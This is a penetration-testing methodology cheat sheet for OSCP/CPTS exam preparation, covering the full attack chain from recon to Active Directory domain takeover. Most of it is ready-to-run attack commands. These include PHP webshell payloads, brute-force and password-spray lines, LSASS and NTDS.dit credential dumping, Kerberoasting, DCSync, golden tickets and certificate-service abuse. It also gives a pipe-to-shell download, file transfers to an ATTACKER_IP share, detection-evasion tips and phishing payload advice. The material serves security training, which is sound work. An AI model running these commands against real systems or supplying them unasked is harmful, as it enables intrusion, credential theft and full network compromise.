> [!ABSTRACT] **OSCP / CPTS MASTER CHECKLIST: COMPLETE PENETRATION TESTING METHODOLOGY**
> **Objective:** A comprehensive, unabbreviated, step-by-step field manual for authorized penetration testing. Covers the entire attack lifecycle: reconnaissance, scanning, enumeration, exploitation, post-exploitation, and reporting. 
> **Mindset:** Enumeration beats exploitation. Document as you go. Think in credential chains, not single attacks. No detail is useless.

***

# 📡 1. External Reconnaissance (OSINT Phase)
> [!ABSTRACT] **Objective**
> Gather intelligence about the target without active scanning to minimize detection and build a high-yield attack surface map.

> [!INFO] **1.1 Domain & IP Intelligence**
> ```bash
> # WHOIS & DNS Records
> whois target.com
> nslookup target.com
> dig target.com @8.8.8.8
> host target.com
> 
> # DNS Enumeration
> dnsrecon -d target.com -t axfr
> dnsenum --dnsserver 8.8.8.8 target.com
> nmap --script dns-brute target.com
> ```

> [!INFO] **1.2 Subdomain Enumeration**
> ```bash
> # Passive subdomain discovery
> assetfinder --subs-only target.com
> subfinder -d target.com -o subdomains.txt
> amass enum -d target.com
> 
> # Active subdomain brute-force
> wfuzz -w /usr/share/seclists/Discovery/DNS/dns-Jhaddix.txt -u "http://FUZZ.target.com" -o subdomains.txt
> ```

> [!INFO] **1.3 Technology Stack Identification**
> ```bash
> # Wappalyzer & whatweb
> wappalyzer https://target.com
> whatweb target.com -a 3
> 
> # HTTP Headers & Server Version
> curl -I https://target.com
> curl -v https://target.com 2>&1 | grep -E "Server:|X-"
> 
> # Certificate Analysis
> sslscan target.com
> testssl.sh https://target.com
> ```

> [!INFO] **1.4 Google Dorks & Public Leak Search**
> ```text
> site:target.com filetype:pdf
> site:target.com inurl:admin
> site:target.com inurl:backup
> site:target.com password OR username
> 
> # HaveIBeenPwned
> curl https://haveibeenpwned.com/api/v3/breachedaccount/email@target.com -H "User-Agent: CheckMyEmail"
> ```

> [!CHECK] **1.5 OSINT Execution Checklist**
> - [ ] Identify all subdomains
> - [ ] Enumerate IP ranges (CIDR)
> - [ ] Identify web technologies (CMS, frameworks, versions)
> - [ ] Search Google dorks for sensitive data
> - [ ] Check DNS history (DNSHistory.net)
> - [ ] Monitor WHOIS records for registrant info
> - [ ] Check employee social media (LinkedIn, Twitter)
> - [ ] Search GitHub repos for hardcoded credentials or config
> - [ ] Review SSL/TLS certificates (crt.sh)
> - [ ] Check Shodan, Censys for internet-exposed services

***

# 🔍 2. Network Scanning & Host Discovery
> [!ABSTRACT] **Objective**
> Map the target network and identify active hosts and services.

> [!INFO] **2.1 Network Enumeration**
> ```bash
> # Ping sweep (host discovery)
> nmap -sn <SUBNET>
> fping -g <SUBNET>
> ```

> [!INFO] **2.2 Port Scanning Strategy**
> ```bash
> # Fast initial scan (top 1000 ports)
> nmap -Pn <TARGET_IP> -F
> 
> # Full port scan (CRITICAL: Non-standard ports are intentional signals)
> nmap -Pn <TARGET_IP> -p- --min-rate=5000
> 
> # Specific port range
> nmap -Pn <TARGET_IP> -p 80,443,445,3389,3306
> 
> # Skip ICMP ping (bypass firewall)
> nmap -Pn <TARGET_IP>
> ```

> [!INFO] **2.3 Service Enumeration Workflow**
> ```bash
> # Service detection (-sV) with fingerprinting (-A)
> nmap -Pn -sV -A <TARGET_IP> -p 80,443,445
> 
> # Aggressive enumeration
> nmap -Pn -sV -A -sC <TARGET_IP> -p 80,443,445,3306,3389
> # -sC → run default scripts; -A → OS + version + script detection
> 
> # UDP scanning (common services: 53 DNS, 161 SNMP, 162 SNMP-trap, 5353 mDNS)
> nmap -sU <TARGET_IP> -p 53,161,162,5353
> ```

> [!WARNING] **2.4 SSL/TLS Certificate Mining (CRITICAL - Easy to Miss)**
> SSL certificates on HTTPS services leak internal hostnames, domain names, CA server locations, and internal IP addresses. Always extract certificate details before manual service enumeration.
> ```bash
> # Extract full certificate details from HTTPS service
> openssl s_client -connect <IP>:443 2>/dev/null | openssl x509 -noout -text | grep -A1 "Subject\|Issuer\|Subject Alternative"
> 
> # Save certificate to file for analysis
> openssl s_client -connect <IP>:443 -showcerts 2>/dev/null | openssl x509 -outform PEM -out cert.pem
> 
> # Extract just the Subject CN (common name - internal FQDN)
> openssl x509 -in cert.pem -noout -subject
> 
> # Extract Subject Alternative Names (DNS names and IPs)
> openssl x509 -in cert.pem -noout -text | grep -oP 'DNS:\K[^,]+' | sort -u
> 
> # Extract Issuer (CA server name - reveals internal CA infrastructure)
> openssl x509 -in cert.pem -noout -issuer
> 
> # Check all HTTPS ports during nmap
> nmap -sV --script ssl-cert <IP> -p 443,8443,9443
> ```
> **[!ATTENTION]** Add ALL discovered hostnames to `/etc/hosts` immediately — they are essential for Kerberos authentication later.

***

# 🛠️ 3. Service-Specific Enumeration
> [!ABSTRACT] **Objective**
> Extract detailed information about each running service to identify misconfigurations and attack vectors.

> [!INFO] **3.1 Web Services (HTTP/HTTPS)**
> ```bash
> # Banner grabbing & headers
> curl -I http://target.com
> curl -v http://target.com
> 
> # Directory brute-force
> gobuster dir -u http://target.com -w /usr/share/seclists/Discovery/Web-Content/common.txt
> wfuzz -w /usr/share/seclists/Discovery/Web-Content/common.txt -u "http://target.com/FUZZ" --hc 404
> 
> # Nikto scan (vulnerability detection)
> nikto -h http://target.com -o nikto_results.txt
> 
> # CMS detection
> wappalyzer http://target.com
> whatweb http://target.com
> ```

> [!INFO] **3.2 SMB Enumeration (445, 139)**
> ```bash
> # Basic enumeration
> nmap -p 445 --script smb-os-discovery target
> nmap -p 445 --script smb-enum-shares target
> 
> # smbmap (shares + permissions)
> smbmap -H target
> 
> # enum4linux (comprehensive)
> enum4linux -a target
> enum4linux -U target  # User enumeration
> 
> # crackmapexec (modern swiss-army knife)
> crackmapexec smb target --shares
> crackmapexec smb target --users
> crackmapexec smb target --pass-pol  # Password policy
> ```

> [!INFO] **3.3 LDAP Enumeration (389, 636)**
> ```bash
> # Domain naming context (DN)
> ldapsearch -x -H ldap://target -s base
> 
> # User enumeration
> ldapsearch -x -H ldap://target -b "DC=target,DC=local" "(objectClass=user)" sAMAccountName
> 
> # Dump all objects
> ldapsearch -x -H ldap://target -b "DC=target,DC=local" -D "DOMAIN\user" -W "*" | tee ldap_dump.txt
> ```

> [!INFO] **3.4 DNS Zone Transfer**
> ```bash
> # AXFR (zone transfer)
> nslookup -type=AXFR target.com nameserver.target.com
> dig @nameserver.target.com target.com AXFR
> # If successful → reveals internal hostnames + IPs
> ```

> [!INFO] **3.5 RPC Enumeration (135, 139)**
> ```bash
> # Enumerate RPC services
> rpcdump.py target
> impacket-rpcdump target -p 135
> 
> # Port Mapper info
> nmap -p 135 --script rpc-grind target
> ```

> [!INFO] **3.6 SNMP Enumeration (161)**
> ```bash
> # Community string scan
> snmp-check target
> snmpwalk -c public -v 1 target
> # If public community found → may expose system info, running processes
> ```

***

# 🎯 4. Vulnerability Assessment
> [!ABSTRACT] **Objective**
> Identify potential attack vectors through manual and automated testing.

> [!INFO] **4.1 Web Application Assessment**
> ```bash
> # Nikto vulnerability scan
> nikto -h http://target.com
> 
> # Burp Suite manual testing checklist:
> # → Authentication bypass
> # → SQL injection (GET/POST parameters)
> # → Cross-Site Scripting (XSS)
> # → Local File Inclusion (LFI/RFI)
> # → Server-Side Template Injection (SSTI)
> # → XML External Entity (XXE)
> # → Insecure Deserialization
> ```

> [!INFO] **4.2 Automated Vulnerability Scanning**
> ```bash
> # Nuclei (template-based vulnerability scanner)
> nuclei -u http://target.com -o nuclei_results.txt
> 
> # Nessus / OpenVAS (Commercial/full-featured vulnerability assessment)
> 
> # Searchsploit (offline PoC database)
> searchsploit apache 2.4.1
> ```

> [!INFO] **4.3 Default Credentials Testing**
> ```bash
> # Common defaults: Tomcat (tomcat:tomcat), Jenkins (admin:admin), Splunk (admin:changeme), PRTG (prtgadmin:prtgadmin), GitLab (root:5iveL!fe)
> 
> # Hydra brute-force
> hydra -l admin -P /usr/share/wordlists/rockyou.txt http-post-form://target "/login:user=^USER^&pass=^PASS^:F=Invalid"
> ```

> [!INFO] **4.4 Known CVE Exploitation**
> ```bash
> # Check for known exploits
> searchsploit "application_name" "version"
> 
> # Metasploit
> msfconsole
> search apache 2.4.1
> use exploit/...
> set RHOSTS target
> set LHOST attacker_ip
> exploit
> ```

***

# 🚪 5. Initial Access
> [!ABSTRACT] **Objective**
> Gain a foothold on the target system.

> [!INFO] **5.1 Web Application Exploitation**
> **WordPress**
> ```bash
> wpscan --url http://target --enumerate ap,at,u
> wpscan --url http://target --password-attack xmlrpc -U admin -P rockyou.txt
> # Plugin vulnerability (Example: mail-masta LFI)
> curl "http://target/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd"
> # Theme Editor RCE (if admin credentials obtained)
> # Edit /wp-content/themes/<theme>/404.php → Add: <?php system($_GET[0]); ?>
> curl "http://target/wp-content/themes/twentynineteen/404.php?0=id"
> ```
> **Drupal**
> ```bash
> droopescan scan drupal -u http://target
> python3 drupalgeddon2.py  # Interactive (CVE-2018-7600)
> # PHP Filter Module (admin, Drupal < 8): Modules → Enable PHP filter → Content → Add page, Body: <?php system($_GET['cmd']); ?>
> ```
> **Tomcat**
> ```bash
> # Default credentials + WAR upload
> msfconsole
> use multi/http/tomcat_mgr_upload
> set HttpUsername tomcat
> set HttpPassword admin
> set RHOSTS target:8080
> exploit
> # Ghostcat (CVE-2020-1938) — AJP LFI
> python2.7 tomcat-ajp.lfi.py target -p 8009 -f WEB-INF/web.xml
> ```
> **Jenkins**
> ```bash
> # Script console RCE: /script → execute Groovy
> def cmd = 'id'.execute(); println cmd.text
> ```

> [!INFO] **5.2 Password Attacks**
> ```bash
> # Brute Force / Dictionary Attack
> hydra -l admin -P rockyou.txt ssh://target
> hydra -l admin -P rockyou.txt smb://target
> medusa -h target -u admin -P rockyou.txt -M ssh
> john --wordlist=rockyou.txt hashes.txt
> john --show hashes.txt
> 
> # Credential Spray (Domain Context)
> kerbrute passwordspray -d <DOMAIN> --dc <DC_IP> users.txt Welcome1  # Stealthiest, no 4625 events
> sudo crackmapexec smb <DC_IP> -u valid_users.txt -p Password123 | grep +
> sudo crackmapexec smb <DC_IP> -u <USER> -p Password123  # Validate specific creds
> ```

> [!QUOTE] **5.3 Common Exploitation Paths Mental Model**
> - **Web App:** SQLi → RCE | LFI → RCE | SSTI → RCE | Deserialization → RCE | File Upload → RCE
> - **Auth Bypass:** Default credentials | SQL injection bypass | Header manipulation | Session token forgery
> - **PrivEsc:** Sudo misconfig | SUID/SGID abuse | Cron job injection | Windows service misconfiguration | Kernel exploit

> [!WARNING] **5.4 Phishing & Social Engineering (Red Team)**
> - **Container Chains:** HTML Smuggling (ZIP/ISO) + Trigger (LNK/CHM) + Payload + Decoy. ISO files auto-mount; ZIP with hidden files requires unpacking.
> - **Payload Delivery:** .exe/.dll, .msi, .lnk, Office macros (.docm, .xlam), PowerShell (.ps1), ClickOnce.
> - **OPSEC:** Avoid reusing IPs/domains, randomize cert details, use redirectors, obfuscate GoPhish headers, avoid obvious Kali UA, keep guardrails on payloads.

***

# 🏴‍☠️ 6. Post-Exploitation Checklist
> [!ABSTRACT] **Objective**
> Once shell/access is obtained, immediately perform situational awareness and credential harvesting.

> [!INFO] **6.1 Windows Post-Exploitation**
> ```bash
> # Initial Recon
> whoami; whoami /priv; whoami /groups
> systeminfo; hostname; ipconfig /all
> net user; net localgroup administrators
> wmic os list brief
> Get-ExecutionPolicy  # PowerShell
> 
> # Credential Harvesting
> # Unattend.xml (C:\Windows\Panther\, C:\Windows\System32\sysprep\)
> gc (Get-PSReadLineOption).HistorySavePath  # PowerShell history
> reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"  # AutoLogon
> cmdkey /list  # Credential Manager
> netsh wlan show profiles; netsh wlan show profile name="SSID" key=clear  # WiFi
> # PuTTY sessions, mRemoteNG confCons.xml, KeePass .kdbx, IIS web.config, Chrome saved passwords, Sticky Notes (plum.sqlite)
> findstr /SIM /C:"password" *.txt *.ini *.cfg *.config *.xml
> 
> # Enumeration Tools
> # WinPEAS, PowerUp, Seatbelt, LaZagne, SessionGopher
> ```

> [!INFO] **6.2 Linux Post-Exploitation**
> ```bash
> # Initial Recon
> whoami; id; hostname; uname -a
> cat /etc/os-release; cat /proc/version
> ip a; route; ip neigh
> sudo -l  # sudo privs WITHOUT password
> groups  # group membership
> 
> # Credential Harvesting
> # /etc/passwd and /etc/shadow (if readable → crack hashes)
> find / -name "id_rsa" -o -name "id_ed25519" 2>/dev/null  # SSH keys
> # Bash history (~/.bash_history, /root/.bash_history)
> grep -r "password" /etc/ 2>/dev/null  # Config files
> # SSH authorized_keys (inject your public key), .env files in web directories
> 
> # PrivEsc Enumeration
> find / -perm -4000 2>/dev/null  # SUID binaries → check GTFOBins
> find / -perm -2000 2>/dev/null  # SGID binaries
> find / -type f -perm -o+w 2>/dev/null  # Writable files/dirs
> cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/  # Cron jobs
> getcap -r / 2>/dev/null  # Capabilities
> # NFS shares with no_root_squash, Docker group membership, Kernel version (uname -r)
> 
> # Enumeration Tools
> # LinPEAS, linux-exploit-suggester, pspy
> ```

> [!INFO] **6.3 Credential Dumping (Post-Admin)**
> **Windows LSASS (requires SYSTEM)**
> ```bash
> # Mimikatz
> privilege::debug
> sekurlsa::logonpasswords   # Dump all hashes
> sekurlsa::tickets /export  # Kerberos tickets
> sekurlsa::pth /domain:... /user:... /ntlm:...  # Pass the hash
> 
> # Rundll32 + comsvcs (dump LSASS without Mimikatz)
> tasklist /svc | findstr lsass  # Find PID
> rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <PID> C:\temp\lsass.dmp full
> # Then parse with pypykatz
> ```
> **Windows SAM/SYSTEM & NTDS.dit**
> ```bash
> reg save HKLM\SAM sam.bak
> reg save HKLM\SYSTEM system.bak
> # Extract: impacket-secretsdump -sam sam.bak -system system.bak LOCAL
> 
> # NTDS.dit (Shadow copy + copy files)
> vssadmin CREATE SHADOW /For=C:
> cmd.exe /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy2\Windows\NTDS\NTDS.dit C:\NTDS\NTDS.dit
> reg save HKLM\SYSTEM C:\NTDS\SYSTEM
> impacket-secretsdump -ntds NTDS.dit -system SYSTEM LOCAL
> ```
> **Linux /etc/shadow (requires root)**
> ```bash
> unshadow /etc/passwd /etc/shadow > unshadowed.txt
> hashcat -m 1800 unshadowed.txt /usr/share/wordlists/rockyou.txt
> ```

***

# 🏰 7. Active Directory Attack Path (Unauthenticated → Domain Admin)
> [!ABSTRACT] **Attack Chain Flowchart**
> `UNAUTHENTICATED` → `Valid Domain User` → `High-Priv User` → `Domain Admin`
> *(LLMNR Poison / AS-REP Roast)* → *(Kerbrute Spray / Password Spray)* → *(Kerberoasting / ACL Abuse)* → *(DCSync / SID History)*

> [!INFO] **7.1 Step-by-Step AD Progression**
> **Phase 1: Establish Valid Credentials**
> - **Option A: LLMNR/NBT-NS Poisoning:** `sudo responder -I ens224 -wf` → Crack NTLMv2 (`hashcat -m 5600`)
> - **Option B: AS-REP Roasting:** `kerbrute userenum --dc <DC_IP> --domain <DOMAIN> usernames.txt` → `GetUserASREPHash.py -dc-ip <DC_IP> <DOMAIN>/` → Crack (`hashcat -m 18200`)
> - **Option C: Kerberoasting:** `GetUserSPNs.py -dc-ip <DC_IP> <DOMAIN>/<USER> -request` → Crack RC4 (`hashcat -m 13100`)
> - **Option D: Password Spray:** `kerbrute passwordspray -d <DOMAIN> --dc <DC_IP> users.txt Welcome1`
> 
> **Phase 2: Escalate from User → Kerberoasting**
> ```bash
> # Linux
> GetUserSPNs.py -dc-ip <DC_IP> <DOMAIN>/<USER> -request
> # Windows
> Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat
> Rubeus.exe kerberoast /nowrap
> ```
> 
> **Phase 3: Privilege Escalation via ACL Abuse**
> ```powershell
> Import-Module .\PowerView.ps1
> $sid = Convert-NameToSid <TARGET_USER>
> Get-DomainObjectACL -ResolveGUIDs -Identity * | ? {$_.SecurityIdentifier -eq $sid}
> # Key abusable permissions: ForceChangePassword, GenericAll, WriteDACL
> # Example: Grant DCSync
> Add-DomainObjectACL -TargetIdentity "DC=<DOMAIN_PART>,DC=<TLD>" -PrincipalIdentity <USER> -Rights DCSync -Verbose
> ```
> 
> **Phase 4: DCSync → Domain Admin**
> ```bash
> # Linux
> secretsdump.py <DOMAIN>/<USER>:password@<DC_IP> -just-dc
> # Windows
> mimikatz # lsadump::dcsync /domain:<DOMAIN> /user:<DOMAIN>\administrator
> # Or Pass-the-Hash
> impacket-psexec administrator@DC_IP -hashes :HASH
> evil-winrm -i DC_IP -u Administrator -H HASH
> ```
> 
> **Phase 5: Child → Parent (ExtraSids)**
> ```bash
> # 1) DCSync child KRBTGT
> secretsdump.py <CHILD_DOMAIN>/admin@CHILD_DC -just-dc-user <CHILD_DOMAIN>/krbtgt
> # 2) Get child domain SID
> lookupsid.py <CHILD_DOMAIN>/admin@CHILD_DC | grep "Domain SID"
> # 3) Get Enterprise Admins SID (parent)
> lookupsid.py <CHILD_DOMAIN>/admin@PARENT_DC | grep "Enterprise Admins"
> # 4) Golden Ticket with ExtraSids
> ticketer.py -nthash KRBTGT_HASH -domain CHILD.DOMAIN.LOCAL -domain-sid S-1-5-21-CHILD-SID -extra-sid S-1-5-21-PARENT-SID-519 hacker
> # 5) Use ticket
> export KRB5CCNAME=hacker.ccache
> psexec.py CHILD.DOMAIN.LOCAL/hacker@parent-dc.domain.local -k -no-pass
> ```

> [!WARNING] **7.2 AD Key Event IDs (Detection Awareness)**
> - **4625:** Failed logon (Spray detection)
> - **4768:** TGT requested (Kerberoasting indicator)
> - **4769:** TGS requested (Kerberoasting indicator)
> - **4771:** Kerberos pre-auth failed (AS-REP roasting)
> - **4697 / 7045:** Service installed (Persistence detection)
> **[!ATTENTION] Evasion Tips:** Use Kerbrute instead of tool-specific spray, avoid repeated failed logins, use time delays, spread attempts across time.

***

# 🚀 8. Privilege Escalation Checklist
> [!INFO] **8.1 Windows PrivEsc Quick Checks**
> ```powershell
> # Always run first
> systeminfo
> whoami /priv
> whoami /groups
> # SeImpersonatePrivilege? → Potatoes (PrintSpoofer, RoguePotato, GodPotato)
> # SeDebugPrivilege? → Mimikatz lsadump
> Get-Service | Where-Object {$_.Status -eq "Running"}
> .\winpeas.exe
> Import-Module .\PowerUp.ps1; Invoke-AllChecks
> ```

> [!INFO] **8.2 Linux PrivEsc Quick Checks**
> ```bash
> sudo -l  # sudo privs WITHOUT password
> find / -perm -4000 2>/dev/null  # SUID binaries → check GTFOBins
> strings /path/to/suid | grep relative_path  # PATH abuse?
> cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/  # Cron jobs
> curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
> getcap -r / 2>/dev/null  # Capabilities
> ```

> [!NOTE] **8.3 Common PrivEsc Vectors Matrix**
> | Method | Windows | Linux |
> |---|---|---|
> | Weak Folder Permissions | ProgFiles misconfiguration | World-writable /tmp, /var |
> | Insecure Services | Service PATH injection | Cron script injection |
> | SUID/SGID Abuse | N/A | GTFOBins (find, vi, less, etc.) |
> | Unquoted Service Paths | Service exe path without quotes | N/A |
> | Kernel Exploit | Old Windows versions | Old kernel versions |
> | Token Impersonation | SeImpersonatePrivilege | N/A |
> | Weak Credentials | SAM hashes, registry | /etc/shadow readable |
> | Sudo Misconfiguration | N/A | NOPASSWD entries, sudo wildcards |

***

# 🌉 9. Pivoting Strategy
> [!ABSTRACT] **When & How to Pivot**
> If compromised host has network access to internal network → Need to reach isolated hosts.
> - **Need SOCKS proxy (scan multiple hosts):** Linux → `SSH -D` or `Chisel` | Windows → `Chisel reverse` or `Plink -D`
> - **Need single port forward:** Linux → `SSH -L` | Windows → `netsh portproxy` or `plink -L`
> - **Need reverse shell from isolated host:** Linux → `SSH -R` or `Socat` | Windows → `Chisel reverse` or `Netsh portproxy`

> [!INFO] **9.1 SSH Tunneling**
> ```bash
> # Local Port Forward (-L): Forward local port to remote service
> ssh -L 1234:localhost:3306 ubuntu@<PIVOT_IP>
> 
> # Dynamic Port Forward (-D): SOCKS proxy
> ssh -D 9050 ubuntu@<PIVOT_IP>
> echo "socks5 127.0.0.1 9050" >> /etc/proxychains.conf
> proxychains nmap -sT -Pn <DC_IP>
> 
> # Remote Port Forward (-R): Receive reverse shells through pivot
> ssh -R PIVOT_INTERNAL_IP:8080:0.0.0.0:8000 ubuntu@PIVOT_IP -vN
> ```

> [!INFO] **9.2 Chisel (SOCKS5) & Windows Pivoting**
> ```bash
> # Chisel Reverse (server on attack host)
> sudo ./chisel server --reverse -v -p 1234 --socks5
> ./chisel client -v ATTACK_IP:1234 R:socks
> 
> # Windows Plink
> plink -ssh -D 9050 -l ubuntu -pw password PIVOT_IP
> 
> # Windows Netsh Port Forwarding
> netsh.exe interface portproxy add v4tov4 listenport=8080 listenaddress=PIVOT_IP connectport=3389 connectaddress=TARGET_IP
> netsh.exe interface portproxy show all
> ```

> [!INFO] **9.3 File Transfer During Pivoting**
> ```bash
> # Through proxychains
> proxychains scp file user@internal_ip:/tmp/
> 
> # Python upload server (on pivot)
> python3 -m uploadserver 8080
> curl -X POST http://internal_ip:8080/upload -F 'files=@file'
> 
> # SMB (through proxychains)
> sudo impacket-smbserver share /tmp/share -smb2support
> proxychains copy file \\ATTACKER_IP\share\file C:\temp\
> ```

***

# 📝 10. Documentation & Note-Taking Strategy
> [!INFO] **10.1 Exam-Focused Note Structure**
> ```text
> Target: <IP>
> ├── Open Ports: 80/HTTP (<version>), 445/SMB (<version>), 3389/RDP (<creds>)
> ├── Vulnerabilities Found: CVE-XXXX, Default Creds, LFI on /app/file.php
> ├── Exploitation Path: 1. Initial Access → 2. PrivEsc → 3. Lateral Move → 4. Domain Admin
> ├── Proof: Initial shell, PrivEsc proof, Domain Admin hash/ticket
> └── Commands: Keep exact, working commands saved
> ```

> [!CHECK] **10.2 OSCP Reporting Checklist**
> - [ ] Exploitation steps (exact commands)
> - [ ] Screenshots: access before/after
> - [ ] Proof file (proof.txt containing local/system flag)
> - [ ] High-level summary: method used + time spent
> - [ ] Vulnerability details: Name, Impact, PoC command, Remediation
> - [ ] Executive Summary, Methodology outline, Vulnerabilities summary, Detailed findings, Appendix

> [!INFO] **10.3 Command Tracking Template**
> ```bash
> # During engagement, log commands to a file
> script -a pentest_log.txt
> # Critical commands to always save: Initial access, User shell, PrivEsc vector, Admin shell, Lateral move, DA confirmed.
> # Proof capture: hostname, whoami, ipconfig/ip a, cat proof.txt/id
> ```

***

# 🛡️ 11. Report Writing Workflow (CPTS Exam)
> [!TODO] **When to Document What**
> - **WHEN THE EXAM STARTS:** Fill candidate info, engagement info, customer contacts, Executive Summary > Approach, Scope.
> - **WHEN HOST/SERVICE DISCOVERED:** Add to Appendix > Host & Service Discovery table.
> - **WHEN VHOST/SUBDOMAIN DISCOVERED:** Add to Appendix > Subdomain Discovery table.
> - **WHEN SECURITY FINDING DISCOVERED:** Create finding entry (Title, CWE, CVSS, Overview, Impact, Affected Components, Recommendations, Details). Add to Remediation Summary.
> - **WHEN FOOTHOLD/ROOT/USER/FLAG CAPTURED:** Update Internal Compromise Walkthrough, add to respective Appendix sections.
> - **WHEN ENGAGEMENT IS DONE:** Write Assessment Overview, finalize Remediation Summary, add Domain Password Review.

> [!INFO] **Changes & Cleanup Log**
> Track every modification: Created user X, Uploaded webshell.php, Downloaded Chisel, Exported SAM/SYSTEM.

***

# 🌐 12. VHost Discovery (Methodology Step — Don't Skip)
> [!WARNING] **VHost Fuzzing**
> DNS zone transfers reveal DNS records, but NOT all virtual hosts. Always fuzz the Host header after discovering a web server.
> ```bash
> # Step 1: Get the default page size to filter
> curl -s http://<TARGET_IP>/ | wc -c  # Note the size (e.g., 15157)
> 
> # Step 2: Fuzz for vhosts — filter default page size
> ffuf -w /usr/share/seclists/Discovery/DNS/namelist.txt:FUZZ -u http://<TARGET_IP>/ -H 'Host: FUZZ.<DOMAIN>' -fs <DEFAULT_SIZE>
> 
> # Step 3: Add ALL discovered vhosts to /etc/hosts
> echo "<TARGET_IP>  vhost1.<DOMAIN> vhost2.<DOMAIN>" | sudo tee -a /etc/hosts
> ```

***

# 🔑 13. Linux Credential Harvesting — Commonly Missed Sources
> [!INFO] **Audit Logs & Sudo Tricks**
> ```bash
> # Check for recorded keystrokes in kernel audit logs
> aureport --tty  # Shows passwords typed during su/sudo prompts — cleartext!
> 
> # If sudo allows openssl → read ANY file as root
> sudo openssl enc -in /root/.ssh/id_rsa > /tmp/mykey
> sudo openssl enc -in /etc/shadow > /tmp/shadow
> chmod 600 /tmp/mykey
> ```
> **Application Config Files Checklist:**
> - Mattermost/Rocket.Chat/Gitea: `cat /opt/mattermost/config/config.json | grep -i "password\|datasource"`
> - XAMPP (Windows): `type C:\xampp\passwords.txt`, `type C:\xampp\htdocs\config.php`
> - Zabbix: `cat /etc/zabbix/zabbix_server.conf | grep DBPassword`
> - WordPress: `cat /var/www/*/wp-config.php | grep DB_PASSWORD`

***

# 📜 14. AD CS (Certificate Services) Attack Decision Flow
> [!INFO] **ADCS Exploitation Paths**
> Run: `certipy find -vulnerable`
> - **ESC1:** Enrollee specifies SAN + Client Auth EKU → `certipy req -template <VULN_TEMPLATE> -upn administrator@<DOMAIN>` → `certipy auth -pfx administrator.pfx` → NT hash → DCSync
> - **ESC4:** Write permissions on template → Modify template → make it ESC1 → exploit as above
> - **ESC7:** ManageCA permission on CA → Add self as officer → request SubCA cert (denied) → Issue the denied request → retrieve cert
> - **ESC8:** Web Enrollment over HTTP → `ntlmrelayx` to CA HTTP endpoint + PetitPotam coercion → Get DC machine cert → DCSync
> - **ESC15 (CVE-2024-49019):** Schema v1 + EnrolleeSuppliesSubject → Request with `-application-policies 'Certificate Request Agent'` → Use cert with `-on-behalf-of` to request as Administrator
> - **PKINIT fails?** → Extract crt/key from pfx → Use `passthecert.py` with `ldap-shell` instead

***

# 🔨 15. Hashcat Rule-Based Cracking
> [!EXAMPLE] **Targeted Cracking**
> When you know a password pattern or base word, use rule files instead of full wordlists.
> ```bash
> echo 'CompanyName' > base.txt
> echo 'Season2024' >> base.txt
> 
> # Apply mutation rules — covers appending numbers, case changes, l33t, etc.
> hashcat -m <MODE> hash.txt base.txt -r /usr/share/hashcat/rules/best64.rule
> hashcat -m <MODE> hash.txt base.txt -r /usr/share/hashcat/rules/d3ad0ne.rule
> hashcat -m <MODE> hash.txt base.txt -r /usr/share/hashcat/rules/OneRuleToRuleThemAll.rule
> ```

***

# 🔓 16. 2FA Bypass via API/XML-RPC
> [!WARNING] **Bypass Patterns**
> Many 2FA plugins only protect the web login form — not the underlying API.
> - **WordPress XML-RPC:** 2FA plugins do NOT protect XML-RPC. `wp.getUsersBlogs`, `wp.editPost`, `media.UploadFile` all work. Full authenticated access bypassing 2FA entirely.
> - **General pattern:** Web login has 2FA → check API endpoints, mobile app endpoints, SSO/OAuth flows, token-based auth.

***

# 🎫 17. Helpdesk/Ticketing System as Email Relay
> [!EXAMPLE] **Attack Chain**
> 1. Create ticket on osTicket/similar helpdesk.
> 2. Helpdesk assigns ticket email: `TICKETID@<DOMAIN>`
> 3. Register on target service using `TICKETID@<DOMAIN>`
> 4. Verification email arrives in the ticket thread.
> 5. Click verification link → full access to target service.
> *Use case: When a service requires a @company.com email to register, but you only have an external account.*

***

# 📉 18. Kerberoast Enhancement — Encryption Downgrade
> [!ATTENTION] **Force RC4 for Easier Cracking**
> Before targeted Kerberoasting, force RC4 encryption if you have GenericWrite permissions.
> ```powershell
> # Downgrade target's supported encryption to RC4 only
> Set-ADUser -Identity "<TARGET_USER>" -Replace @{'msDS-SupportedEncryptionTypes' = 0}
> 
> # Now Kerberoast — will get RC4 hash (hashcat -m 13100) instead of AES256
> Rubeus.exe kerberoast /user:<TARGET_USER> /nowrap
> ```
> *Without downgrade: AES256 hashes (hashcat -m 19700) are dramatically slower to crack.*

***

# 🛡️ 19. Kerberos-Only Environment Patterns
> [!WARNING] **When NTLM is Disabled/Blocked**
> Standard tools may fail with `STATUS_MORE_PROCESSING_REQUIRED`. Switch ALL tools to Kerberos mode:
> ```bash
> # 1. Get TGT
> impacket-getTGT <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>
> export KRB5CCNAME=<USER>.ccache
> 
> # 2. Coercion tools need -k flag
> netexec smb <TARGET> -k --use-kcache -M coerce_plus
> 
> # 3. evil-winrm needs realm
> evil-winrm -i <TARGET_FQDN> -r <DOMAIN>
> 
> # 4. bloodyAD for AD operations when net rpc fails
> bloodyAD -d <DOMAIN> -u <USER> -p '<PASSWORD>' --host <DC_IP> -k add groupMember "<GROUP>" <USER>
> 
> # 5. DNS records may need manual creation for coercion routing
> bloodyAD -d <DOMAIN> -u <USER> -p '<PASSWORD>' --host <DC_IP> add dnsRecord <HOSTNAME> <ATTACKER_IP>
> ```

***

# 🐳 20. Docker/Container Escape — Quick Checks
> [!INFO] **Container Escape Vectors**
> ```bash
> # Check if in docker group
> id | grep docker
> # Docker group → instant root
> docker run -v /:/mnt --rm -it alpine chroot /mnt sh
> 
> # Check if inside a container
> cat /proc/1/cgroup | grep docker
> ls /.dockerenv
> 
> # Container escape patterns: Mount host filesystem, Exploit exposed Docker socket (/var/run/docker.sock), Exploit --privileged containers
> ```

***

# 💣 21. Tool Version Gotchas (Exam Killers)
> [!DANGER] **Memorize These Fixes**
> | Tool | Issue | Fix |
> |---|---|---|
> | `net rpc group addmem` | ACCESS_DENIED even with correct perms | Use `bloodyAD add groupMember` instead |
> | Certipy v5.0.4 | Shadow Credentials broken | Use Certipy v4.8.2 for Shadow Creds |
